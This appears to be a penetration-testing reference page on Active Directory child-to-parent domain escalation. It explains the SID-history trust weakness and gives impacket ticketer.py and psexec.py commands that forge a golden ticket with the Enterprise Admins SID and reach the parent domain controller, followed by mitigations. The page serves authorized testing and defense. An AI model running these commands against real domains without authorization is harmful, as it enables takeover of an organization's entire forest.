[Home](../README.md) / [Active Directory](README.md) / Active Directory: Domain trusts

# Child to parent domain

| Reference | Details |
|---|---|
| **Summary** | Control of a child domain can be extended to the whole forest. |
| **Impact** | Full control of the forest. |
| **Typical severity** | Critical |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html) |
| **Tools** | Mimikatz, Rubeus, Impacket |
| **Remediation** | Protect child domains like the root domain and separate them with forests if needed. |
| **Practice** | 1 step-by-step test |

**On this page:** [What it is](#what-it-is) · [Information you need](#information-you-need) · [Tests](#tests) · [Mitigation](#mitigation)

## What it is

The domain is not a security boundary. The forest is. The `krbtgt` key of a child domain can sign a ticket that contains the SID of **Enterprise Admins** in its extra SIDs (SID history). The parent domain accepts it, because SID filtering is not applied inside a forest.

## Information you need

| Value | Source |
|---|---|
| `krbtgt` hash of the child domain | [DCSync](12-dcsync.md) |
| SID of the child domain | `Get-DomainSID` or `lookupsid.py` |
| SID of Enterprise Admins | Root domain SID followed by `-519` |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Prove forest access</b></summary>

**Goal:** Show that the child domain controls the parent.

**Method:** Create a ticket with the extra SID and read one folder on the parent DC. Use a lab, or written approval.

**Steps**

1. Confirm that both domains are in scope.
2. From Linux, create the ticket:

```bash
ticketer.py -nthash KRBTGT_HASH -domain child.example.local -domain-sid CHILD_SID -extra-sid ROOT_SID-519 testuser
export KRB5CCNAME=testuser.ccache
```

3. Check access with one harmless command:

```bash
psexec.py child.example.local/testuser@DC01.example.local -k -no-pass -target-ip DC_IP
```

4. From Windows, check with `dir \\DC01.example.local\c$` after you load the ticket with Mimikatz or Rubeus.
5. Delete the ticket with `klist purge` and remove the ticket file.

`raiseChild.py` does all steps automatically. Do not use it on live systems, because you cannot control each step.

</details>

## Mitigation

- Treat every domain in a forest as equally important.
- Put systems that need real separation in another forest.
- Reset `krbtgt` twice after a compromise.
- Alert on tickets that contain SIDs of another domain.

---

Previous: [Domain trusts](18-trusts.md) | Next: [Cross-forest attacks](20-cross-forest.md)
